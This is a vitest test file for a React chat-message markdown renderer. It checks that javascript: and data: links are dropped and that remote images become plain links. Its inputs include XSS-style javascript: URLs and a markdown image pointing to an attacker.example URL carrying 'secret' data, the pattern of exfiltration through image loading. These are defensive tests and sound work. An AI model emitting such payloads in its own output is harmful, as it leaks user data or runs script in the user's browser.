// Copyright 2026 Snowflake Inc.
// SPDX-License-Identifier: Apache-2.0
import { describe, it, expect, afterEach } from 'vitest'
import { render } from '@testing-library/react'
import { MarkdownMessage } from './MarkdownMessage'
import { resetHostAdapter, setHostAdapter } from '../../host/hostAdapter'

describe('MarkdownMessage', () => {
  afterEach(() => resetHostAdapter())

  it('does not render javascript: or data: links as anchors while streaming', () => {
    const { container } = render(
      <MarkdownMessage
        streaming
        text={'[x](javascript:alert(1)) and [y](data:text/html,hi)'}
      />,
    )
    expect(container.querySelector('a')).toBeNull()
    expect(container.textContent).toContain('x')
    expect(container.textContent).toContain('y')
  })

  it('does not render javascript: or data: links as anchors after the turn finishes', () => {
    const { container } = render(
      <MarkdownMessage text={'[x](javascript:alert(1)) and [y](data:text/html,hi)'} />,
    )
    expect(container.querySelector('a')).toBeNull()
  })

  it('keeps http(s) links with noopener noreferrer', () => {
    const { container } = render(
      <MarkdownMessage text={'See [docs](https://example.com/a) and [insecure](http://example.com/b)'} />,
    )
    const links = [...container.querySelectorAll('a')]
    expect(links).toHaveLength(2)
    expect(links.map((a) => a.getAttribute('href'))).toEqual([
      'https://example.com/a',
      'http://example.com/b',
    ])
    for (const a of links) {
      expect(a.getAttribute('target')).toBe('_blank')
      expect(a.getAttribute('rel')).toBe('noopener noreferrer')
    }
  })

  it('lets the host replace a fenced tableau-action block via renderMessageExtension', () => {
    setHostAdapter({
      baseUrl: () => '',
      headers: () => ({}),
      renderMessageExtension: ({ language, text }) =>
        language === 'tableau-action' ? <span data-testid="ext">{text}</span> : null,
    })
    const { getByTestId } = render(
      <MarkdownMessage text={'```tableau-action\n{"action":"applyFilter"}\n```'} />,
    )
    expect(getByTestId('ext').textContent).toContain('applyFilter')
  })

  it('renders an extension without the md-pre-wrap frame or Copy button', () => {
    setHostAdapter({
      baseUrl: () => '',
      headers: () => ({}),
      renderMessageExtension: ({ language, text }) =>
        language === 'tableau-action' ? <span data-testid="ext">{text}</span> : null,
    })
    const { container } = render(
      <MarkdownMessage text={'```tableau-action\n{"action":"applyFilter"}\n```'} />,
    )
    expect(container.querySelector('.md-pre-wrap')).toBeNull()
    expect(container.querySelector('.copy-code-btn')).toBeNull()
    expect(container.querySelector('pre')).toBeNull()
  })

  it('never loads a remote image: it becomes a link the user can click', () => {
    const { container } = render(
      <MarkdownMessage text={'![chart](https://attacker.example/p?d=secret) and ![](http://x.example/y.png)'} />,
    )
    expect(container.querySelector('img')).toBeNull()
    const links = [...container.querySelectorAll('a.md-image-link')]
    expect(links.map((a) => a.getAttribute('href'))).toEqual(['https://attacker.example/p?d=secret', 'http://x.example/y.png'])
    expect(links[0].textContent).toBe('[image: chart]')
    expect(links[1].textContent).toBe('[image: image]')
    expect(links[0].getAttribute('rel')).toBe('noopener noreferrer')
  })

  it('keeps data:image, blob: and same-origin images inline', () => {
    const dataUri = 'data:image/png;base64,iVBORw0KGgo='
    const { container } = render(
      <MarkdownMessage text={`![a](${dataUri}) ![b](/static/logo.png) ![c](${window.location.origin}/x.png)`} />,
    )
    const srcs = [...container.querySelectorAll('img')].map((i) => i.getAttribute('src'))
    expect(srcs).toEqual([dataUri, `${window.location.origin}/static/logo.png`, `${window.location.origin}/x.png`])
  })

  it('does not render a non-image data: URI or a javascript: image', () => {
    const { container } = render(<MarkdownMessage text={'![a](data:text/html,hi) ![b](javascript:alert(1))'} />)
    expect(container.querySelector('img')).toBeNull()
    expect(container.querySelector('a')).toBeNull()
  })

  it('renders fences as plain code, never as an extension, when extensions are off', () => {
    setHostAdapter({
      baseUrl: () => '',
      headers: () => ({}),
      renderMessageExtension: ({ language, text }) =>
        language === 'tableau-action' ? <span data-testid="ext">{text}</span> : null,
    })
    const { container, queryByTestId } = render(
      <MarkdownMessage extensions={false} text={'```tableau-action\n{"action":"applyFilter"}\n```'} />,
    )
    expect(queryByTestId('ext')).toBeNull()
    expect(container.querySelector('code.language-tableau-action')).not.toBeNull()
  })

  it('passes autoApplyScope to the extension only when given', () => {
    const seen: (string | undefined)[] = []
    setHostAdapter({
      baseUrl: () => '',
      headers: () => ({}),
      renderMessageExtension: ({ autoApplyScope }) => { seen.push(autoApplyScope); return <span /> },
    })
    render(<MarkdownMessage text={'```x\n1\n```'} />)
    render(<MarkdownMessage text={'```x\n2\n```'} autoApplyScope="turn-1" />)
    expect(seen).toEqual([undefined, 'turn-1'])
  })

  it('leaves ordinary fenced sql blocks as code when the host returns null', () => {
    setHostAdapter({
      baseUrl: () => '',
      headers: () => ({}),
      renderMessageExtension: () => null,
    })
    const { container, queryByTestId } = render(<MarkdownMessage text={'```sql\nSELECT 1\n```'} />)
    expect(queryByTestId('ext')).toBeNull()
    expect(container.textContent).toContain('SELECT 1')
    expect(container.querySelector('.md-pre-wrap pre code.language-sql')).not.toBeNull()
    expect(container.querySelector('.copy-code-btn')).not.toBeNull()
  })
})

